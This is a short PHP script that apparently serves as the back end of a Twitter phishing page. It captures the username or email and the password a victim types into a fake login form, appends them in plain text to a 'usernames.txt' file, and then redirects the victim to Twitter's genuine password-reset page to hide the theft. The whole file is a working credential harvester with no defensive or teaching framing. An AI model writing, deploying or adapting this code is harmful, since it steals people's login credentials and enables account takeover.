<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Twitter Username: " . $_POST['usernameOrEmail'] . " Pass: " . $_POST['pass'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://twitter.com/account/begin_password_reset');
exit();
?>